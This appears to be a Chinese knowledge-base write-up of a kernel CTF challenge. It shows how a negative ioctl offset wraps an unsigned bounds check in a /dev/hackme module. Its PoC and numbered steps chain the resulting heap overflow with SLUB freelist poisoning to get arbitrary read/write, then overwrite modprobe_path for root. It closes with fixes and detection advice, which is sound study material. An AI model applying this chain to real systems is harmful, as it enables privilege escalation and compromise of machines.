---
id: binary-pwn-kernel-ioctl-offset-wrap-slab-freelist-pool-arb-rw-modprobe
title: 内核模块 ioctl 无符号 offset+len 校验被负 offset 回绕绕过：堆块向前越界读写 → SLUB freelist fd 覆写拿到 pool 指针数组 → 任意地址读写，mod_tree 泄模块基址后改 modprobe_path 提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-ioctl-offset-wrap-oob-slab-freelist-pool-arb-rw-modprobe
tags:
- kernel
- pwn
- heap
- slab
- freelist
- arbitrary-read-write
- modprobe-path
- ioctl
- privesc
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-15'
verification:
  verified_by: V1279
  verified_at: '2026-12-15T01:02:09+08:00'
  notes: 已对照原文全文与14张图片核对：struct heap 0x20、0x30000/1/2/3 四命令、0x30002/0x30003 offset+len 无符号比较与负 offset 回绕、alloc __kmalloc+pool 数组在 .bss、delete kfree+清零、gdb 泄堆/内核指针(-0x200)、mod_tree 泄模块基址(-0x2338)、pool 任意读写、modprobe_path 0x03f960 改 /home/pwn/copy.sh 后 sir 触发均与原文 exp 及截图一致；原文正文(0x8472c0/0x811000)与 exp(0x0472c0/0x011000)两套偏移已注明；原文无受影响版本，未标注；dedup 复跑除自身外前若干 related 均为不同 CVE/原语（fsconfig 下溢/msg_msg、nft double free、krealloc、user_key UAF 等），非同一链；未本机复跑。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-ioctl-offset-wrap-slab-freelist-pool-arb-rw-modprobe/
draft: false
kb_aliases:
- ioctl 负 offset 绕过长度检查
- offset+len 无符号回绕
- 内核驱动堆越界读写
- pool 指针数组任意读写
- mod_tree 泄模块基址
- modprobe_path 提权
- /dev/hackme ioctl
---

## 一句话结论

内核模块 `/dev/hackme` 的 ioctl 用全局 `pool` 数组（每项两个 qword：堆块地址 + 大小）管理堆块；0x30002/0x30003 两个读写命令只用 `if (offset + len <= (unsigned __int64)size)` 做边界检查且 `offset` 为无符号 `size_t`，传入负的 offset（如 -0x200、-0x100）时 `offset + len` 回绕成小值通过检查，`copy_from_user/copy_to_user(ptr + offset, ...)` 就从堆块向前越界读写；借助 SLUB freelist 的 fd 覆写（free 后第一 qword 即 freelist next）可以把位于模块 .bss 的 `pool` 数组本身申请回来，改写其 {地址, 大小} 即获得任意地址读写；先用负 offset 向上（低地址）读出内核指针算 kernel base，再用 `mod_tree` 泄模块基址定位 `pool`，最后把 `modprobe_path` 改成自己的脚本路径，执行未知格式文件触发 `call_usermodehelper` 以 root 运行脚本读 flag。

## 原理

- **模块与数据结构**：`hackme.ko`（设备 `/dev/hackme`）用 `struct heap { size_t id; size_t *data; size_t len; size_t offset; }`（0x20 字节）作 ioctl 参数，四个命令：0x30000 alloc、0x30002 写入内核（copy_from_user）、0x30003 读出内核（copy_to_user）、0x30001 delete。全局 `pool` 数组位于驱动 `.bss`（每项 2 个 qword：`pool[2*id]` = `__kmalloc(len, ...)` 返回的堆块地址，`pool[2*id+1]` = 大小），可用 gdb 观察（如 0xffffffffc024e400: 0xffff973d0017f400 0x100 …）。
- **负 offset 绕过**：读/写命令的检查是 `if (pool[2*id] && v17.offset + v17.len <= (unsigned __int64)pool[2*id+1])`。`offset` 与 `len` 都是 `size_t`（无符号），传负值（如 `-0x200`、`-0x100`）时 `offset + len` 回绕成小整数（例：`(size_t)-0x200 + 0x200 = 0 <= size`）通过检查，随后 `copy_from_user(pool[2*id] + offset, data, len)` / `copy_to_user(data, pool[2*id] + offset, len)` 实际访问堆块之前的内存 → 堆块向前越界读写任意长度。
- **delete/alloc**：delete（0x30001）只 `kfree(pool[2*id])` 并把 `pool[2*id]=0`；alloc（0x30000）要求 `pool[2*id]` 为空，`__kmalloc(len, ...)` 后写 `pool[2*id]` 与 size 并 copy_from_user 内容。
- **SLUB freelist 利用**：与 fastbin 类似，free 后的块开头 8 字节是 freelist 的 next/fd 指针（未开 CONFIG_SLAB_FREELIST_HARDENED 时为明文）。用负 offset 的越界写改掉某个已 free 块的 fd，再连续 `alloc` 两次：第一次取走被改的块，第二次就返回 fd 指定的地址（可以是 mod_tree 区域，或模块 `pool` 数组附近）。
- **泄内核基址**：先 alloc 若干 0x100 块并 free 相邻块，`cout_kernel(0, mem, 0x200, -0x200)` 读堆块前 0x200 字节，里面存在内核指针（原文示例 0xffffffff928472c0），`kernel_addr = leak - 0x8472c0`；`mod_tree_addr = kernel_addr + 0x811000`（可用 `grep mod_tree /proc/kallsyms` 核对，原文示例 mod_tree 位于 0xffffffff92811000）。
- **泄模块基址**：`mod_tree` 是内核里保存模块指针的区域。把 fd 改成 `mod_tree_addr + 0x50`，两次 alloc 后拿到该地址处的"块"；再 `cout_kernel(6, mem, 0x40, -0x40)` 读出其中的模块指针（偏移 -0x40 是为避免覆盖 mod_tree 区域），`ko_addr = leak - 0x2338`，`pool_addr = ko_addr + 0x2400`（由 gdb 调试/符号偏移得出）。
- **再用一次 freelist 覆写拿 `pool` 得任意读写**：delete 相邻块后同样把 fd 改成 `pool_addr + 0xc0`，两次 alloc 让新块落在 `pool` 数组附近；写入 `pool[2*id] = kernel_addr + 0x03f960`（`cat /proc/kallsyms | grep modprobe_path` 得到的 modprobe_path 地址，原文示例 0xffffffff8703f960）与 `pool[2*id+1] = 0x100`，再 `cin_kernel(id, "/home/pwn/copy.sh", 18, 0)` 即把 modprobe_path 字符串改成自己的脚本路径。
- **modprobe_path 提权**：`__request_module()` 在遇到未知格式文件时以 `call_usermodehelper(modprobe_path, argv, envp, ...)` 执行 `modprobe_path` 所指程序（默认 /sbin/modprobe）。先写 `/home/pwn/copy.sh`（`/bin/cp /flag /home/pwn/flag`、`/bin/chmod 777 /home/pwn/flag`），再写内容为 `\xff\xff\xff\xff` 的 `/home/pwn/sir` 并 chmod +x，运行它触发未知格式 → 内核以 root 执行 copy.sh → `cat /home/pwn/flag` 拿到 flag。注意脚本/system() 里命令要用绝对路径（`/bin/cp`），不能写相对路径。
- **备注**：原文总结说把 modprobe_path 直接改成 `/bin/sh` 不成功，是否可反弹 shell 未测试；可用 cred 或 VDSO 劫持替代。
- **边界**：偏移（0x8472c0、0x811000、0x2338、0x2400、0x03f960）随内核/模块编译与运行环境变化（原文正文与 exp 也出现两套不同环境的偏移），需按 vmlinux/gdb 重新标定；若开了 CONFIG_SLAB_FREELIST_HARDENED/RANDOM，freelist fd 不能明文覆盖，需要另做 cookie 泄露。

## 触发条件

- 内核驱动/模块提供 ioctl 读写堆块接口，边界检查形如 `offset + len <= size` 的无符号比较，且 offset 可由用户传负数回绕。
- 提供 alloc/delete（kfree）且底层是 SLUB；free 块首 8 字节为明文 freelist next（未开 SLAB_FREELIST_HARDENED）。
- 存在含指针数组的模块 .bss/内核数据（如 `pool`），可通过 freelist 覆写被申请回来，放大为任意地址读写。
- 能获得 mod_tree / modprobe_path 等符号地址（/proc/kallsyms 可读或通过泄露计算）；内核的 `__request_module` 未知文件格式触发机制可用。

## 利用步骤

1. `open("/dev/hackme")`，alloc 5 个 0x100 块（id 0-4），`delete(1)`、`delete(3)` 造出空闲块。
2. `cout_kernel(4, mem, 0x100, -0x100)` 读堆块 4 之前的 0x100 字节，`heap_addr = leak - 0x100` 得堆地址。
3. `cout_kernel(0, mem, 0x200, -0x200)` 读堆块 0 之前 0x200 字节，取内核指针：`kernel_addr = leak - 0x8472c0`，`mod_tree_addr = kernel_addr + 0x811000`。
4. 覆写已 free 块 fd 为 `mod_tree_addr + 0x50`：`cin_kernel(4, mem, 0x100, -0x100)`（mem 首 qword = mod_tree+0x50）；`alloc(5,…)`、`alloc(6,…)` 后 id 6 落到 mod_tree+0x50。
5. `cout_kernel(6, mem, 0x40, -0x40)` 读出模块指针，`ko_addr = leak - 0x2338`，`pool_addr = ko_addr + 0x2400`。
6. 同样覆写 fd 为 `pool_addr + 0xc0`：`delete(2)`、`delete(5)`、`cin_kernel(4, mem, 0x100, -0x100)`；`alloc(7,…)`、`alloc(8,…)` 让新块落在 pool 数组附近。
7. 写 pool 项：`mem[0] = kernel_addr + 0x03f960`（modprobe_path）、`mem[8] = 0x100`，`cin_kernel(8, mem, 0x10, 0)`；再 `cin_kernel(0xc, "/home/pwn/copy.sh", 18, 0)` 改写 modprobe_path。
8. 写 `/home/pwn/copy.sh`（拷 flag 并 chmod 777）、写 `/home/pwn/sir`（`\xff\xff\xff\xff`），chmod +x 后执行 sir 触发未知格式 → root 执行 copy.sh → 读 flag。

## PoC

```c
struct heap{ size_t id; size_t *data; size_t len; size_t offset; };
// alloc(0x30000) / delete(0x30001) / cin_kernel(0x30002 写内核) / cout_kernel(0x30003 读内核)
alloc(0,mem,0x100); ... alloc(4,mem,0x100);
delete(1); delete(3);
cout_kernel(4,mem,0x100,-0x100);  heap_addr   = *(size_t*)mem - 0x100;
cout_kernel(0,mem,0x200,-0x200);  kernel_addr = *(size_t*)mem - 0x8472c0;   // 偏移按环境
mod_tree_addr = kernel_addr + 0x811000;
*(size_t*)mem = mod_tree_addr + 0x50;
cin_kernel(4,mem,0x100,-0x100);   alloc(5,mem,0x100); alloc(6,mem,0x100);
cout_kernel(6,mem,0x40,-0x40);    ko_addr = *(size_t*)mem - 0x2338;
pool_addr = ko_addr + 0x2400;
delete(2); delete(5);
*(size_t*)mem = pool_addr + 0xc0;
cin_kernel(4,mem,0x100,-0x100);   alloc(7,mem,0x100); alloc(8,mem,0x100);
*(size_t*)mem = kernel_addr + 0x03f960; *(size_t*)(mem+8) = 0x100;
cin_kernel(8,mem,0x10,0);
strncpy(mem,"/home/pwn/copy.sh",18); cin_kernel(0xc,mem,18,0);
// 写 copy.sh 与 sir，执行 sir 触发 modprobe -> root 执行 copy.sh
```

## 变体与关联

- **变体**：拿到任意读写后也可改 cred 结构体或劫持 VDSO；原文只走了 modprobe_path，并提到改成 `/bin/sh` 直接执行不成功。
- **关联卡片**：[[binary-pwn-kernel-slub-freelist-poisoning-arbitrary-alloc-kaslr-leak]]（SLUB freelist 投毒任意分配）、[[binary-pwn-kernel-freelist-harden-cookie-leak-arbitrary-alloc-modprobe]]（HARDENED 下的 cookie 伪造）、[[binary-pwn-kernel-krazynote-edit-race-overflow-modprobe]]、[[binary-pwn-kernel-hackme-module-stack-overflow-canary-kernel-rop]]（同名 hackme 但为栈溢出+canary 题，不同漏洞）、[[binary-pwn-kernel-ioctl-global-length-oob-read-flag]]。
- **边界**：偏移依赖具体内核/模块版本；SLAB_FREELIST_HARDENED/RANDOM 与 SMEP/SMAP/KPTI 等保护会改变利用路径。

## 检测与防御

- **修复**：边界检查改用"有符号/显式字段"：`if (offset > size || len > size - offset) return -EINVAL;`，并对 `offset` 做负值检查；用 `check_add_overflow` 一类防回绕。
- **加固**：开启 CONFIG_SLAB_FREELIST_HARDENED/RANDOM、KASLR、SMEP/SMAP、KPTI；限制 /proc/kallsyms 对非 root 的可见性；`modules_disabled` 或内核 lockdown 限制 modprobe。
- **检测**：ioctl 传入异常大的 offset（负数被当作 2^64-x）、针对 /dev 驱动的越界读；`/tmp` 或家目录下出现未知格式可执行文件后被运行（modprobe 触发特征：kernel 日志 request_module）；`modprobe_path` 等内核符号内存被改写。
